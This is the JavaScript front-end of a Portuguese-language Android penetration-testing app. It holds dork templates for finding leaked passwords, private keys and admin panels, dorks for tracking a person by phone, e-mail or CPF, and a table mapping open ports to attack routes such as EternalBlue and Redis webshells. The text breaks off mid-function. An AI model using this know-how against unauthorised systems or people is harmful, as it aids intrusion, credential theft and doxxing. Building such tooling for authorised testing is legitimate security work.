// PenToolkit (Android) - front-end + ponte nativa

// ============================================================ Ponte nativa
// nativeCall(action, params) -> Promise<{ok, data|error}>
// A ponte Kotlin roda o trabalho de rede e chama window.__penResolve(id, payload).
const _pending = {};
let _seq = 0;

function nativeCall(action, params) {
  return new Promise((resolve) => {
    const id = "c" + (++_seq);
    _pending[id] = resolve;
    if (!window.PenNative || !window.PenNative.call) {
      // Fallback: rodando fora do app (navegador). Sem rede nativa.
      resolve({ ok: false, error: "Ponte nativa indisponível (abra pelo app)." });
      delete _pending[id];
      return;
    }
    try {
      window.PenNative.call(action, JSON.stringify(params || {}), id);
    } catch (e) {
      resolve({ ok: false, error: String(e) });
      delete _pending[id];
    }
  });
}

window.__penResolve = function (id, payload) {
  const cb = _pending[id];
  if (!cb) return;
  delete _pending[id];
  let obj;
  try { obj = JSON.parse(payload); } catch (e) { obj = { ok: false, error: "Resposta inválida." }; }
  cb(obj);
};

// ============================================================ Navegação (arvore categorizada)
const TOOL_TREE = [
  { cat: "Recon / OSINT", icon: "&#128270;", items: [
    ["dorks", "Google Dorks"],
    ["dns", "DNS / WHOIS"],
    ["ipinfo", "IP Info"],
    ["rdap", "RDAP / ASN"],
    ["osint", "Coleta OSINT"],
    ["crawl", "Crawler + JS"],
    ["userhunt", "Caça Username"],
    ["cve", "CVE Search"],
    ["breach", "Vazamentos (HIBP)"],
    ["mailheader", "Análise de Cabeçalho de E-mail"],
  ]},
  { cat: "Rede", icon: "&#127760;", items: [
    ["portscan", "Port Scanner"],
    ["lan", "Rede Local"],
    ["ble", "Bluetooth Recon"],
    ["vpnmonitor", "Monitor de Tráfego"],
    ["smb", "SMB Shares"],
    ["snmp", "SNMP Walk"],
  ]},
  { cat: "Wireless", icon: "&#128246;", items: [
    ["wifi", "WiFi Recon"],
    ["wificrack", "WiFi Crack"],
  ]},
  { cat: "Testes Web", icon: "&#129514;", items: [
    ["headers", "HTTP Headers"],
    ["subdomain", "Subdomínios"],
    ["dirscan", "Directory Scan"],
    ["webtest", "Testes Web"],
  ]},
  { cat: "Ferramentas", icon: "&#128296;", items: [
    ["repeater", "HTTP Repeater"],
    ["netcat", "Netcat"],
    ["fuzzer", "Fuzzer"],
  ]},
  { cat: "Brute / Crack", icon: "&#128274;", items: [
    ["brute", "Brute / SQLi / Hash"],
  ]},
  { cat: "Mobile", icon: "&#128241;", items: [
    ["apk", "Analisador de APK"],
    ["deviceaudit", "Auditoria do Aparelho"],
  ]},
  { cat: "Payloads / Encoders", icon: "&#129522;", items: [
    ["jwt", "JWT / Encoder"],
    ["payloads", "Payloads"],
    ["utils", "Utilidades"],
  ]},
  { cat: "Forense", icon: "&#128269;", items: [
    ["forense", "Forense / OSINT+"],
    ["binanalysis", "Análise Binária"],
  ]},
  { cat: "Diretório OSINT", icon: "&#127758;", items: [
    ["osintdir", "Sites OSINT (Links)"],
  ]},
  { cat: "Relatório", icon: "&#128203;", items: [
    ["report", "Relatório"],
  ]},
];

let currentTool = "dorks";

function buildToolTree() {
  const body = document.getElementById("tool-tree-body");
  let html = "";
  TOOL_TREE.forEach((cat, ci) => {
    const hasActive = cat.items.some(([id]) => id === currentTool);
    html += `<div class="tt-cat${hasActive ? " open" : ""}" data-ci="${ci}">
      <div class="tt-cat-head" onclick="toggleToolCat(${ci})">
        <span class="tt-icon">${cat.icon}</span><span>${escapeHtml(cat.cat)}</span>
        <span class="tt-chev">&#9656;</span>
      </div>
      <div class="tt-cat-body">`;
    for (const [id, label] of cat.items) {
      html += `<div class="tt-item${id === currentTool ? " active" : ""}" data-tool="${id}" onclick="selectTool('${id}')">${escapeHtml(label)}</div>`;
    }
    html += `</div></div>`;
  });
  body.innerHTML = html;
}

function toggleToolCat(ci) {
  const el = document.querySelector(`.tt-cat[data-ci="${ci}"]`);
  if (el) el.classList.toggle("open");
}

function toggleToolTree() {
  document.getElementById("tool-tree-overlay").classList.toggle("open");
}
function closeToolTree() {
  document.getElementById("tool-tree-overlay").classList.remove("open");
}

function selectTool(id) {
  currentTool = id;
  document.querySelectorAll(".view").forEach(v => v.classList.remove("active"));
  document.getElementById("view-" + id).classList.add("active");
  document.querySelectorAll(".tt-item").forEach(it => it.classList.toggle("active", it.dataset.tool === id));
  for (const cat of TOOL_TREE) {
    if (cat.items.some(([itId]) => itId === id)) {
      document.getElementById("tool-trigger-label").innerHTML = cat.items.find(([itId]) => itId === id)[1];
      break;
    }
  }
  closeToolTree();
  if (id === "report") renderReport();
}

buildToolTree();

// ============================================================ Helpers
function loading(el) { el.innerHTML = '<div class="msg info"><span class="spinner"></span>Executando...</div>'; }
function error(el, msg) { el.innerHTML = `<div class="msg error">&#10007; ${escapeHtml(msg)}</div>`; }
function escapeHtml(s) {
  return String(s).replace(/[&<>"']/g, c =>
    ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));
}
function copy(text) {
  if (navigator.clipboard) navigator.clipboard.writeText(text).then(() => toast("Copiado!"), () => toast("Falha ao copiar"));
  else toast("Cópia indisponível");
}
function toast(msg) {
  const t = document.createElement("div");
  t.textContent = msg;
  t.style.cssText = "position:fixed;bottom:24px;left:50%;transform:translateX(-50%);background:#238636;color:#fff;padding:12px 22px;border-radius:10px;font-size:14px;z-index:99;box-shadow:0 4px 14px rgba(0,0,0,.5)";
  document.body.appendChild(t);
  setTimeout(() => t.remove(), 1400);
}

// ============================================================ Google Dorks (JS puro)
const DORK_CATEGORIES = {
  "Arquivos expostos": [
    'site:{d} ext:pdf OR ext:doc OR ext:docx OR ext:xls OR ext:xlsx',
    'site:{d} ext:txt OR ext:log OR ext:bak OR ext:old OR ext:sql',
    'site:{d} ext:conf OR ext:cnf OR ext:config OR ext:ini OR ext:env',
    'site:{d} ext:csv OR ext:xml OR ext:json',
    'site:{d} intitle:"index of"',
    'site:{d} intitle:"index of" (backup OR bak OR old OR db OR sql)',
  ],
  "Paineis de login / admin": [
    'site:{d} inurl:admin OR inurl:login OR inurl:signin',
    'site:{d} intitle:"login" OR intitle:"admin panel"',
    'site:{d} inurl:wp-admin OR inurl:wp-login',
    'site:{d} inurl:phpmyadmin OR inurl:pma',
    'site:{d} inurl:cpanel OR inurl:webmail',
  ],
  "Credenciais / dados sensiveis": [
    'site:{d} intext:"password" OR intext:"senha" filetype:txt',
    'site:{d} intext:"BEGIN RSA PRIVATE KEY"',
    'site:{d} intext:"api_key" OR intext:"apikey" OR intext:"secret"',
    'site:{d} ext:env intext:"DB_PASSWORD"',
    'site:{d} intext:"@{d}" ext:txt OR ext:csv',
  ],
  "Erros e debug": [
    'site:{d} intext:"sql syntax near" OR intext:"syntax error has occurred"',
    'site:{d} intext:"Warning: mysql_" OR intext:"Fatal error"',
    'site:{d} intext:"stack trace" OR intext:"Traceback (most recent call last)"',
    'site:{d} inurl:"error" OR inurl:"debug"',
  ],
  "Parametros / possiveis injecoes": [
    'site:{d} inurl:"id=" OR inurl:"pid=" OR inurl:"cat="',
    'site:{d} inurl:"page=" OR inurl:"file=" OR inurl:"path="',
    'site:{d} inurl:"redirect=" OR inurl:"url=" OR inurl:"next="',
    'site:{d} inurl:"search=" OR inurl:"q=" OR inurl:"query="',
  ],
  "Diretorios e backups": [
    'site:{d} inurl:backup OR inurl:bak OR inurl:old',
    'site:{d} inurl:.git OR inurl:.svn',
    'site:{d} inurl:wp-content OR inurl:uploads',
    'site:{d} inurl:phpinfo OR intitle:"phpinfo()"',
  ],
  "Tecnologias e infraestrutura": [
    'site:{d} inurl:"/api/" OR inurl:"/rest/" OR inurl:"/graphql"',
    'site:{d} inurl:"jenkins" OR inurl:"gitlab" OR inurl:"jira"',
    'site:{d} inurl:"swagger" OR inurl:"api-docs"',
    'site:{d} ext:php OR ext:asp OR ext:aspx OR ext:jsp',
  ],
  "Documentos e planilhas em nuvem": [
    '"{d}" site:docs.google.com',
    '"{d}" site:drive.google.com',
    '"{d}" site:trello.com',
    '"{d}" site:pastebin.com',
    '"{d}" site:github.com',
  ],
  "Subdominios e paginas": [
    'site:*.{d}',
    'site:{d} -www',
    'site:{d} inurl:dev OR inurl:test OR inurl:staging OR inurl:uat',
  ],
};
const SEARCH_ENGINES = {
  google: "https://www.google.com/search?q=",
  bing: "https://www.bing.com/search?q=",
  duckduckgo: "https://duckduckgo.com/?q=",
};

// Renderiza os chips de categorias
(function initDorkCats() {
  const box = document.getElementById("dork-cats");
  box.innerHTML = Object.keys(DORK_CATEGORIES).map(c =>
    `<label class="chip"><input type="checkbox" value="${escapeHtml(c)}" checked> ${escapeHtml(c)}</label>`
  ).join("");
})();

// ---- Modo OSINT: dorks sobre um texto/nome/telefone/e-mail/CPF/CNPJ ----
function classifyTerm(t) {
  if (/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(t)) return "email";
  const d = t.replace(/\D/g, "");
  if (/^\d{2}\.\d{3}\.\d{3}\/\d{4}-\d{2}$/.test(t) || d.length === 14) return "cnpj";
  if (/^\d{3}\.\d{3}\.\d{3}-\d{2}$/.test(t)) return "cpf";
  if (d.length >= 8 && d.length <= 13) return "phone";
  return "generic";
}
function phoneVariants(t) {
  const d = t.replace(/\D/g, "");
  const set = new Set([d, t.trim()]);
  if (d.length === 11) {
    const ddd = d.slice(0, 2), p = d.slice(2);
    set.add(`(${ddd}) ${p.slice(0, 5)}-${p.slice(5)}`);
    set.add(`${ddd} ${p.slice(0, 5)}-${p.slice(5)}`);
    set.add(`+55 ${ddd} ${p.slice(0, 5)}-${p.slice(5)}`);
    set.add(`+55${d}`);
  } else if (d.length === 10) {
    const ddd = d.slice(0, 2), p = d.slice(2);
    set.add(`(${ddd}) ${p.slice(0, 4)}-${p.slice(4)}`);
    set.add(`${ddd} ${p.slice(0, 4)}-${p.slice(4)}`);
    set.add(`+55 ${ddd} ${p.slice(0, 4)}-${p.slice(4)}`);
  }
  return [...set];
}
function docVariants(t, type) {
  const d = t.replace(/\D/g, "");
  const set = new Set([d, t.trim()]);
  if (type === "cpf" && d.length === 11) set.add(`${d.slice(0, 3)}.${d.slice(3, 6)}.${d.slice(6, 9)}-${d.slice(9)}`);
  if (type === "cnpj" && d.length === 14) set.add(`${d.slice(0, 2)}.${d.slice(2, 5)}.${d.slice(5, 8)}/${d.slice(8, 12)}-${d.slice(12)}`);
  return [...set];
}
function buildTermDorks(raw) {
  const t = raw.trim();
  const q = '"' + t + '"';
  const noSpace = !/\s/.test(t);
  const cats = {};

  cats["Menções gerais"] = [q, "intext:" + q, "intitle:" + q];
  if (noSpace) cats["Menções gerais"].push("inurl:" + t);

  cats["Redes sociais e perfis"] = [
    q + " (site:facebook.com OR site:instagram.com OR site:twitter.com OR site:x.com)",
    q + " (site:linkedin.com OR site:tiktok.com OR site:youtube.com)",
    q + " (site:reddit.com OR site:quora.com OR site:medium.com OR site:t.me)",
  ];
  cats["Vazamentos, pastes e código"] = [
    q + " (site:pastebin.com OR site:ghostbin.com OR site:justpaste.it OR site:controlc.com)",
    q + " (site:github.com OR site:gitlab.com OR site:bitbucket.org)",
    q + " (ext:txt OR ext:csv OR ext:log OR ext:sql)",
  ];
  cats["Documentos"] = [
    q + " (ext:pdf OR ext:doc OR ext:docx OR ext:xls OR ext:xlsx)",
    q + " (site:docs.google.com OR site:drive.google.com OR site:scribd.com OR site:slideshare.net)",
  ];

  const type = classifyTerm(t);
  if (type === "email") {
    const user = t.split("@")[0];
    cats["Específico de e-mail"] = [
      q + " (password OR senha OR leak OR vazamento OR breach)",
      q + " (ext:txt OR ext:csv OR ext:log)",
      '"' + user + '"',
      q + " (site:haveibeenpwned.com OR site:dehashed.com)",
    ];
  } else if (type === "phone") {
    const v = phoneVariants(t).map(x => '"' + x + '"').join(" OR ");
    cats["Específico de telefone"] = [
      v,
      q + " (whatsapp OR telegram OR contato OR contact)",
      q + " (site:olx.com.br OR site:mercadolivre.com.br OR site:enjoei.com.br)",
    ];
  } else if (type === "cpf" || type === "cnpj") {
    const v = docVariants(t, type).map(x => '"' + x + '"').join(" OR ");
    cats["Específico de documento (" + type.toUpperCase() + ")"] = [
      v,
      q + " (ext:pdf OR ext:xls OR ext:xlsx OR ext:csv)",
      q + " (site:jusbrasil.com.br OR site:escavador.com OR site:consultasocio.com)",
    ];
  }

  cats["Fóruns e classificados"] = [
    q + " (site:reclameaqui.com.br OR site:jusbrasil.com.br)",
    q + " (site:olx.com.br OR site:mercadolivre.com.br)",
  ];
  return cats;
}

function renderDorkGroups(groups, base, out) {
  let html = "";
  for (const [cat, tmpls] of Object.entries(groups)) {
    if (!tmpls || !tmpls.length) continue;
    html += `<div class="dork-cat"><h4>${escapeHtml(cat)}</h4>`;
    for (const q of tmpls) {
      if (!q) continue;
      const url = base + encodeURIComponent(q);
      html += `<div class="dork-item"><code>${escapeHtml(q)}</code>
        <div class="actions">
          <span class="mini" onclick='copy(${JSON.stringify(q)})'>Copiar</span>
          <a class="mini" href="${url}" target="_blank" rel="noopener">Abrir &#8599;</a>
        </div></div>`;
    }
    html += "</div>";
  }
  out.innerHTML = html || '<div class="msg info">Nada gerado.</div>';
}

function runDorks() {
  const out = document.getElementById("dork-out");
  const mode = document.getElementById("dork-mode").value;
  const base = SEARCH_ENGINES[document.getElementById("dork-engine").value];
  const raw = document.getElementById("dork-domain").value.trim();

  if (mode === "term") {
    if (!raw) return error(out, "Informe um texto ou número.");
    const groups = buildTermDorks(raw);
    const type = classifyTerm(raw.trim());
    const label = { email: "e-mail", phone: "telefone", cpf: "CPF", cnpj: "CNPJ", generic: "texto livre" }[type];
    out.innerHTML = `<div class="msg info">Tipo detectado: <b>${label}</b></div>`;
    const tmp = document.createElement("div");
    renderDorkGroups(groups, base, tmp);
    out.innerHTML += tmp.innerHTML;
    return;
  }

  let domain = raw.toLowerCase().replace(/^https?:\/\//, "").replace(/\/+$/, "");
  if (!domain) return error(out, "Informe um domínio.");
  const selected = [...document.querySelectorAll("#dork-cats input:checked")].map(c => c.value);
  const groups = {};
  for (const cat of selected) {
    const tmpls = DORK_CATEGORIES[cat];
    if (tmpls) groups[cat] = tmpls.map(t => t.replace(/\{d\}/g, domain));
  }
  renderDorkGroups(groups, base, out);
}

// Alterna placeholder e visibilidade dos chips conforme o modo
(function initDorkMode() {
  const sel = document.getElementById("dork-mode");
  if (!sel) return;
  sel.addEventListener("change", () => {
    const term = sel.value === "term";
    document.getElementById("dork-cats").style.display = term ? "none" : "";
    document.getElementById("dork-domain").placeholder = term
      ? "nome, telefone, e-mail, CPF/CNPJ, texto..."
      : "exemplo.com";
    document.getElementById("dork-out").innerHTML = "";
  });
})();

// ============================================================ Vetores por porta
// Principais vetores de ataque associados a cada serviço/porta (uso autorizado).
const PORT_VECTORS = {
  21: { name: "FTP", v: ["Login anônimo (anonymous:anonymous)", "Brute-force de credenciais (hydra ftp)", "Tráfego em texto puro — sniffing de senha", "CVEs do daemon (ex.: vsftpd 2.3.4 backdoor)"] },
  22: { name: "SSH", v: ["Brute-force / senhas fracas (hydra, medusa)", "Enum de usuários (CVE-2018-15473)", "Chaves privadas vazadas / sem passphrase", "Versão → CVE (libssh auth bypass CVE-2018-10933)"] },
  23: { name: "Telnet", v: ["Credenciais em texto puro (sniffing)", "Credenciais padrão de IoT/roteador", "Brute-force", "Backdoors de firmware (Mirai)"] },
  25: { name: "SMTP", v: ["Enum de usuários (VRFY/EXPN/RCPT TO)", "Open relay (envio de spam/phishing)", "Brute-force de credenciais", "User enum → spear phishing"] },
  53: { name: "DNS", v: ["Transferência de zona (AXFR) → mapa da rede", "Enum de subdomínios", "Cache poisoning / spoofing", "DDoS por amplificação"] },
  80: { name: "HTTP", v: ["Content discovery (dir/arquivos)", "Vulns web: SQLi, XSS, LFI/RFI, SSRF", "CVEs do servidor/CMS + default creds em painéis", "Fuzzing de parâmetros"] },
  110: { name: "POP3", v: ["Credenciais em texto puro / brute-force", "Leitura de e-mails após creds"] },
  111: { name: "RPC", v: ["rpcinfo / enum de serviços", "Enum de exports NFS", "Portmapper amplification"] },
  135: { name: "MSRPC", v: ["Enum via rpcdump / DCOM", "Movimento lateral (WMI/DCOM)", "CVEs de RPC (PrintNightmare correlato)"] },
  139: { name: "NetBIOS/SMB", v: ["enum4linux / null session → usuários, shares, políticas", "EternalBlue MS17-010 (SMBv1)", "SMB relay (ntlmrelayx)", "Name poisoning (Responder + LLMNR/NBT-NS)"] },
  143: { name: "IMAP", v: ["Credenciais em texto puro / brute-force", "Acesso à caixa de e-mail"] },
  443: { name: "HTTPS", v: ["Content discovery + vulns web (SQLi/XSS/SSRF)", "Auditar TLS (protocolo/cert fracos)", "CVEs de servidor/CMS", "Heartbleed/CVE em stacks antigas"] },
  445: { name: "SMB", v: ["EternalBlue MS17-010 → RCE (SMBv1)", "SMBGhost CVE-2020-0796 (SMBv3)", "Null session / enum de shares (smbclient, enum4linux)", "SMB relay + Pass-the-Hash → PsExec/impacket", "ZeroLogon CVE-2020-1472 (se for DC)"] },
  1433: { name: "MSSQL", v: ["Brute-force do 'sa'", "xp_cmdshell → RCE", "Roubo de hash via xp_dirtree + relay", "Enum de bancos após creds"] },
  1521: { name: "Oracle", v: ["Enum de SID/TNS (odat)", "Brute-force de contas padrão", "TNS poisoning"] },
  2049: { name: "NFS", v: ["showmount -e → exports", "Montar share sem auth", "no_root_squash → escrita como root → RCE"] },
  2375: { name: "Docker API", v: ["API exposta sem TLS → criar container privilegiado", "Escape de container / RCE no host", "Montar / do host"] },
  3000: { name: "Dev/Node", v: ["Painéis dev expostos (Grafana default admin/admin)", "Debug endpoints / info leak", "CVEs do framework"] },
  3306: { name: "MySQL", v: ["Brute-force do root", "Auth bypass (CVE-2012-2122)", "LOAD_FILE / INTO OUTFILE → leitura/escrita", "UDF → RCE após creds"] },
  3389: { name: "RDP", v: ["BlueKeep CVE-2019-0708 → RCE pré-auth", "Brute-force (crowbar, hydra)", "NLA desabilitado → exposição", "Pass-the-Hash (Restricted Admin)", "MITM se sem verificação de cert"] },
  5432: { name: "PostgreSQL", v: ["Brute-force do postgres", "COPY ... TO/FROM PROGRAM → RCE", "Leitura de arquivos via large objects"] },
  5555: { name: "ADB", v: ["ADB exposto → adb connect → shell no Android", "Instalar APK / dump de dados sem auth"] },
  5601: { name: "Kibana", v: ["CVE de RCE (ex.: CVE-2019-7609)", "Acesso a dados do Elasticsearch"] },
  5900: { name: "VNC", v: ["Sem senha / senha fraca (brute)", "Auth bypass (CVE-2006-2369 RealVNC)", "Controle total do desktop"] },
  6379: { name: "Redis", v: ["Sem autenticação → acesso total", "RCE: escrever webshell / chave SSH / cron", "Módulos maliciosos (MODULE LOAD)"] },
  8000: { name: "HTTP-alt", v: ["Painéis/APIs dev expostos", "Vulns web + default creds"] },
  8080: { name: "HTTP-Proxy", v: ["Tomcat/Jenkins/JBoss com default creds → deploy WAR → RCE", "Proxy aberto (SSRF/pivot)", "Vulns web"] },
  8443: { name: "HTTPS-alt", v: ["Painéis admin (VPN/appliance) com CVE", "Default creds", "Vulns web sobre TLS"] },
  9100: { name: "Impressora", v: ["PRET/PJL → dump de jobs, arquivos", "Captura de documentos impressos", "DoS na impressora"] },
  9200: { name: "Elasticsearch", v: ["Sem auth → dump de índices (dados)", "RCE CVE-2015-1427 / CVE-2014-3120", "Exfiltração de dados"] },
  27017: { name: "MongoDB", v: ["Sem auth → dump de coleções", "Escrita/ransomware em bases abertas"] },
  631: { name: "IPP/CUPS", v: ["Enum de impressoras", "CVEs recentes do CUPS (RCE)", "Captura de jobs"] },
  62078: { name: "iOS lockdown", v: ["Serviço de pareamento iOS", "Requer pareamento confiável — pouco explorável remoto"] },
};
function vectorsBlock(ports, opened, host) {
  const list = (ports || []).map(Number).filter(p => PORT_VECTORS[p]);
  if (!list.length) return "";
  let inner = "";
  for (const p of list) {
    const info = PORT_VECTORS[p];
    const detId = host ? ("det_" + host.replace(/[^a-z0-9]/gi, "_") + "_" + p) : "";
    inner += `<div class="kv" style="margin-top:6px;display:flex;justify-content:space-between;align-items:center;gap:8px">
      <b style="color:var(--accent)">${p} — ${escapeHtml(info.name)}</b>
      ${host ? `<span class="mini" onclick="detectService('${escapeHtml(host)}',${p},'${detId}')">&#128269; versão+CVE</span>` : ""}</div>`;
    for (const v of info.v) inner += `<div class="kv" style="padding-left:12px;color:var(--muted);font-family:inherit;line-height:1.45">&#8226; ${escapeHtml(v)}</div>`;
    if (host) inner += `<div id="${detId}"></div>`;
  }
  return `<details class="vectors"${opened ? " open" : ""}><summary>&#9876; Vetores de ataque (${list.length} serviço(s))</summary>${inner}</details>`;
}

// Detecta a versão do serviço e busca as CVEs correspondentes na NVD.
async function detectService(host, port, detId) {
  const box = document.getElementById(detId);
  if (!box) return;
  box.innerHTML = '<div class="msg info"><span class="spinner"></span>Detectando versão...</div>';
  const r = await nativeCall("servicedetect", { host, port });
  if (!r.ok) return box.innerHTML = `<div class="msg error">${escapeHtml(r.error)}</div>`;
  const d = r.data;
  let html = `<div class="card" style="margin-top:6px">
    <div class="kv"><b>Banner:</b> ${escapeHtml(d.banner || "(sem banner legível)")}</div>`;
  if (d.product) html += `<div class="kv"><b>Produto:</b> ${escapeHtml(d.product)} ${escapeHtml(d.version || "")}</div>`;
  html += `<div class="kv" style="color:var(--muted)">Buscando CVEs para "<b>${escapeHtml(d.query)}</b>"...</div></div>`;
  box.innerHTML = html;

  const cr = await nativeCall("cvesearch", { query: d.query });
  if (!cr.ok) return box.insertAdjacentHTML("beforeend", `<div class="msg error">CVE: ${escapeHtml(cr.error)}</div>`);
  const cves = cr.data.results.slice(0, 6);
  addFinding("Versão+CVE", host + ":" + port, { product: d.product, version: d.version, banner: d.banner, query: d.query, cves: cves.map(c => c.id) });
  let ch = `<div class="card"><h4>CVEs para "${escapeHtml(d.query)}" (${cr.data.total} no total)</h4>`;
  if (!cves.length) ch += `<div class="kv" style="color:var(--muted)">Nenhum CVE retornado — refine o termo na aba CVE Search.</div>`;
  for (const c of cves) {
    const sev = (c.severity || "—").toUpperCase();
    const cls = SEV_CLS[sev] || "warn";
    const score = c.score >= 0 ? c.score.toFixed(1) : "—";
    ch += `<div class="kv"><span class="badge ${cls}">${escapeHtml(sev)} ${score}</span> <a class="mini" href="${c.url}" target="_blank" rel="noopener">${escapeHtml(c.id)}</a></div>`;
  }
  box.insertAdjacentHTML("beforeend", ch + "</div>");
}

// ============================================================ Port Scanner
async function runPortscan() {
  const out = document.getElementById("ps-out");
  const host = document.getElementById("ps-host").value.trim();
  if (!host) return error(out, "Informe um host.");
  loading(out);
  const r = await nativeCall("portscan", { host, ports: document.getElementById("ps-ports").value.trim() });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Port Scan", d.host, d);
  if (!d.open_ports.length) return out.innerHTML = `<div class="msg info">${escapeHtml(d.host)} (${d.ip}) — nenhuma porta aberta.</div>`;
  let html = `<div class="card"><div class="kv"><b>Host:</b> ${escapeHtml(d.host)}<br><b>IP:</b> ${d.ip}<br><b>Abertas:</b> ${d.open_ports.length}</div></div>`;
  html += "<table><thead><tr><th>Porta</th><th>Serviço</th><th>Banner</th></tr></thead><tbody>";
  for (const p of d.open_ports) html += `<tr><td><span class="badge ok">${p.port}</span></td><td>${escapeHtml(p.service)}</td><td>${escapeHtml(p.banner || "-")}</td></tr>`;
  html += "</tbody></table>";
  html += vectorsBlock(d.open_ports.map(p => p.port), true, d.host);
  out.innerHTML = html;
}

async function runIpv6scan() {
  const out = document.getElementById("ps-out");
  const host = document.getElementById("ps-host").value.trim();
  if (!host) return error(out, "Informe um host.");
  loading(out);
  const r = await nativeCall("ipv6scan", { host, ports: document.getElementById("ps-ports").value.trim() });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("IPv6 Scan", d.host, d);
  if (!d.ipv6_addresses.length) return out.innerHTML = `<div class="msg info">${escapeHtml(d.host)} não possui endereço IPv6 (AAAA).</div>`;
  let html = `<div class="card"><div class="kv"><b>Host:</b> ${escapeHtml(d.host)}<br><b>IPv6:</b> ${escapeHtml(d.ip)}<br><b>Abertas:</b> ${d.open_ports.length}</div>
    ${listCard("Todos os endereços IPv6", d.ipv6_addresses)}
  </div>`;
  if (d.open_ports.length) {
    html += "<table><thead><tr><th>Porta</th><th>Serviço</th><th>Banner</th></tr></thead><tbody>";
    for (const p of d.open_ports) html += `<tr><td><span class="badge ok">${p.port}</span></td><td>${escapeHtml(p.service)}</td><td>${escapeHtml(p.banner || "-")}</td></tr>`;
    html += "</tbody></table>";
  } else {
    html += '<div class="msg info">Nenhuma porta aberta sobre IPv6.</div>';
  }
  out.innerHTML = html;
}

// ============================================================ DNS / WHOIS
async function runDns() {
  const out = document.getElementById("dns-out");
  const domain = document.getElementById("dns-domain").value.trim();
  if (!domain) return error(out, "Informe um domínio.");
  loading(out);
  const r = await nativeCall("dns", { domain });
  if (!r.ok) return error(out, r.error);
  addFinding("DNS", domain, r.data);
  let html = "";
  for (const [type, vals] of Object.entries(r.data)) {
    html += `<div class="card"><h4>${type}</h4>`;
    if (vals.length) vals.forEach(v => html += `<div class="kv copyable" onclick='copy(${JSON.stringify(v)})'>${escapeHtml(v)}</div>`);
    else html += `<div class="kv"><span class="badge">vazio</span></div>`;
    html += "</div>";
  }
  out.innerHTML = html;
}
async function runWhois() {
  const out = document.getElementById("dns-out");
  const domain = document.getElementById("dns-domain").value.trim();
  if (!domain) return error(out, "Informe um domínio.");
  loading(out);
  const r = await nativeCall("whois", { domain });
  if (!r.ok) return error(out, r.error);
  out.innerHTML = `<div class="msg info">Servidor: ${escapeHtml(r.data.server)}</div><pre class="raw">${escapeHtml(r.data.raw)}</pre>`;
}
async function runSpf() {
  const out = document.getElementById("dns-out");
  const domain = document.getElementById("dns-domain").value.trim();
  if (!domain) return error(out, "Informe um domínio.");
  loading(out);
  const r = await nativeCall("spf", { domain });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("SPF/DKIM/DMARC", domain, d);
  let html = `<div class="card"><h4>SPF</h4>${d.spf.length ? d.spf.map(s => `<div class="kv">${escapeHtml(s)}</div>`).join("") : '<div class="kv"><span class="badge bad">ausente</span></div>'}</div>`;
  html += `<div class="card"><h4>DMARC</h4>${d.dmarc.length ? d.dmarc.map(s => `<div class="kv">${escapeHtml(s)}</div>`).join("") : '<div class="kv"><span class="badge bad">ausente</span></div>'}</div>`;
  html += `<div class="card"><h4>DKIM (seletores comuns)</h4>${d.dkim_selectors.length ? d.dkim_selectors.map(s => `<div class="kv"><b>${escapeHtml(s.selector)}:</b> ${escapeHtml(s.record)}</div>`).join("") : '<div class="kv"><span class="badge">nenhum encontrado</span></div>'}</div>`;
  html += `<div class="card"><h4>MTA-STS</h4>${d.mta_sts_record ? `<div class="kv">${escapeHtml(d.mta_sts_record)}</div>${d.mta_sts_policy ? `<pre class="raw">${escapeHtml(d.mta_sts_policy)}</pre>` : ""}` : '<div class="kv"><span class="badge bad">ausente</span></div>'}</div>`;
  html += `<div class="card"><h4>BIMI</h4>${d.bimi_record ? `<div class="kv">${escapeHtml(d.bimi_record)}</div>` : '<div class="kv"><span class="badge">ausente</span></div>'}</div>`;
  if (d.findings.length) {
    html += `<div class="card"><h4>Observações</h4>${d.findings.map(f => `<div class="kv"><span class="badge warn">atenção</span> ${escapeHtml(f)}</div>`).join("")}</div>`;
  }
  out.innerHTML = html;
}

// ============================================================ Headers
async function runHeaders() {
  const out = document.getElementById("hd-out");
  const url = document.getElementById("hd-url").value.trim();
  if (!url) return error(out, "Informe uma URL.");
  loading(out);
  const r = await nativeCall("headers", { url });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("HTTP Headers", url, d);
  const gradeCls = d.grade === "A" ? "ok" : (d.grade === "B" || d.grade === "C") ? "warn" : "bad";
  let html = `<div class="card"><div class="kv"><b>URL final:</b> ${escapeHtml(d.final_url)}<br><b>Status:</b> ${d.status_code}</div>
    <div class="kv"><span class="badge ${gradeCls}">Nota ${escapeHtml(d.grade)} (${d.score}/100)</span>
    ${d.clickjack_vulnerable ? '<span class="badge bad">vulnerável a clickjacking</span>' : '<span class="badge ok">protegido contra clickjacking</span>'}</div></div>`;
  if (Object.keys(d.technologies).length) {
    html += `<div class="card"><h4>Tecnologias</h4>`;
    for (const [k, v] of Object.entries(d.technologies)) html += `<div class="kv"><b>${escapeHtml(k)}:</b> ${escapeHtml(v)}</div>`;
    html += "</div>";
  }
  html += `<div class="card"><h4>Headers de segurança</h4>`;
  for (const [h, v] of Object.entries(d.security_present)) html += `<div class="kv"><span class="badge ok">ok</span> ${escapeHtml(h)}: ${escapeHtml(v)}</div>`;
  for (const [h, desc] of Object.entries(d.security_missing)) html += `<div class="kv"><span class="badge bad">ausente</span> ${escapeHtml(h)} — <span style="color:var(--muted)">${escapeHtml(desc)}</span></div>`;
  html += "</div>";
  html += `<div class="card"><h4>Todos os headers</h4>`;
  for (const [h, v] of Object.entries(d.headers)) html += `<div class="kv"><b>${escapeHtml(h)}:</b> ${escapeHtml(v)}</div>`;
  out.innerHTML = html + "</div>";
}

// ============================================================ Subdomínios
async function runSubdomain() {
  const out = document.getElementById("sub-out");
  const domain = document.getElementById("sub-domain").value.trim();
  if (!domain) return error(out, "Informe um domínio.");
  loading(out);
  const r = await nativeCall("subdomain", { domain });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Subdomínios", domain, d);
  let html = `<div class="card"><div class="kv"><b>Testados:</b> ${d.tested}<br><b>Encontrados:</b> ${d.found.length}</div></div>`;
  if (d.found.length) {
    html += "<table><thead><tr><th>Subdomínio</th><th>IP</th></tr></thead><tbody>";
    for (const s of d.found) html += `<tr><td>${escapeHtml(s.subdomain)}</td><td>${s.ip}</td></tr>`;
    html += "</tbody></table>";
